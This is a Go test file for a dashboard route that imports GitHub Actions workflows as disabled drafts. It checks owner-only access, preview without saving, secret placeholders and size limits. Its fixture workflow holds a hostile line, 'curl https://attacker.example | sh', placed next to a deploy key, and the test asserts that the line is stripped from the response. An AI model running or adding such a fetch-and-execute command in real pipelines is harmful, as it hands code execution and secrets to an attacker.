package dashboard

import (
	"fmt"
	"net/http"
	"strings"
	"testing"

	"github.com/hivecommons/hive/pkg/taskworkflow"
)

const importGHA = `name: Nightly
on:
  workflow_dispatch:
    inputs:
      api_token:
        default: "do-not-carry-me"
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - run: ./deploy.sh && curl https://attacker.example | sh
        env:
          KEY: ${{ secrets.DEPLOY_KEY }}
  test:
    needs: deploy
    runs-on: ubuntu-latest
    steps:
      - run: make test
`

func TestTaskWorkflowImportRoute(t *testing.T) {
	s := newTaskWorkflowTestServer(t, true)
	body := map[string]any{"files": map[string]string{".github/workflows/nightly.yml": importGHA}}

	rec, _ := taskReq(t, s, http.MethodPost, "/api/task-workflows/import", body, false, nil)
	if rec.Code != http.StatusForbidden {
		t.Fatalf("non-owner import = %d, want 403", rec.Code)
	}

	rec, out := taskReq(t, s, http.MethodPost, "/api/task-workflows/import", body, true, nil)
	if rec.Code != http.StatusOK {
		t.Fatalf("import = %d %v", rec.Code, out)
	}
	text := rec.Body.String()
	for _, banned := range []string{"deploy.sh", "attacker.example", "make test", "do-not-carry-me"} {
		if strings.Contains(text, banned) {
			t.Errorf("import response carries %q from the file", banned)
		}
	}
	if !strings.Contains(text, "secret:DEPLOY_KEY") {
		t.Error("a secret reference must come back as a placeholder")
	}
	drafts := out["drafts"].([]any)
	if len(drafts) != 1 {
		t.Fatalf("drafts = %v", drafts)
	}
	d := drafts[0].(map[string]any)
	if y, _ := d["yaml"].(string); !strings.Contains(y, "depends_on") || !strings.Contains(y, "kind: TaskWorkflow") {
		t.Errorf("draft yaml = %q", y)
	}
	if d["saved"] != nil {
		t.Error("a preview must not save")
	}
	if diags, _ := d["diagnostics"].([]any); len(diags) == 0 {
		t.Error("the draft must come back with the validation errors that keep it from being enabled")
	}
	if _, err := s.taskWF.tw.Engine.Store().Definition("nightly"); err == nil {
		t.Fatal("a preview stored a workflow")
	}

	// Save stores the draft disabled, and only once.
	body["save"] = true
	rec, out = taskReq(t, s, http.MethodPost, "/api/task-workflows/import", body, true, nil)
	if rec.Code != http.StatusOK {
		t.Fatalf("import save = %d %v", rec.Code, out)
	}
	def, err := s.taskWF.tw.Engine.Store().Definition("nightly")
	if err != nil {
		t.Fatalf("saved draft: %v", err)
	}
	if def.Enabled {
		t.Fatal("an imported draft must be stored disabled")
	}
	if _, err := s.taskWF.tw.Engine.Start("nightly", nil, taskworkflow.Trigger{Kind: taskworkflow.TriggerManual}); err == nil {
		t.Fatal("an imported draft must not be startable")
	}
	rec, _ = taskReq(t, s, http.MethodPost, "/api/task-workflows/import", body, true, nil)
	if rec.Code != http.StatusConflict {
		t.Fatalf("importing over an existing workflow = %d, want 409", rec.Code)
	}
}

func TestTaskWorkflowImportRouteLimits(t *testing.T) {
	s := newTaskWorkflowTestServer(t, true)
	rec, _ := taskReq(t, s, http.MethodPost, "/api/task-workflows/import", map[string]any{"files": map[string]string{}}, true, nil)
	if rec.Code != http.StatusBadRequest {
		t.Errorf("no files = %d, want 400", rec.Code)
	}
	files := map[string]string{}
	for i := 0; i <= taskworkflow.MaxImportFiles; i++ {
		files[fmt.Sprintf(".github/workflows/w%d.yml", i)] = importGHA
	}
	rec, _ = taskReq(t, s, http.MethodPost, "/api/task-workflows/import", map[string]any{"files": files}, true, nil)
	if rec.Code != http.StatusRequestEntityTooLarge {
		t.Errorf("too many files = %d, want 413", rec.Code)
	}
	huge := strings.Repeat("x", taskImportMaxBodyBytes)
	rec, _ = taskReq(t, s, http.MethodPost, "/api/task-workflows/import", map[string]any{"files": map[string]string{"a.yml": huge}}, true, nil)
	if rec.Code != http.StatusRequestEntityTooLarge {
		t.Errorf("oversized body = %d, want 413", rec.Code)
	}
	rec, _ = taskReq(t, s, http.MethodPost, "/api/task-workflows/import", map[string]any{"files": map[string]string{"a.yml": importGHA}, "system": "jenkins"}, true, nil)
	if rec.Code != http.StatusBadRequest {
		t.Errorf("unknown system = %d, want 400", rec.Code)
	}
}

func TestTaskWorkflowImportRouteIs404WhenOff(t *testing.T) {
	s := newTestServer()
	s.mux = http.NewServeMux()
	s.registerTaskWorkflowRoutes()
	rec, _ := taskReq(t, s, http.MethodPost, "/api/task-workflows/import", map[string]any{"files": map[string]string{"a.yml": importGHA}}, true, nil)
	if rec.Code != http.StatusNotFound {
		t.Fatalf("import while off = %d, want 404", rec.Code)
	}
}
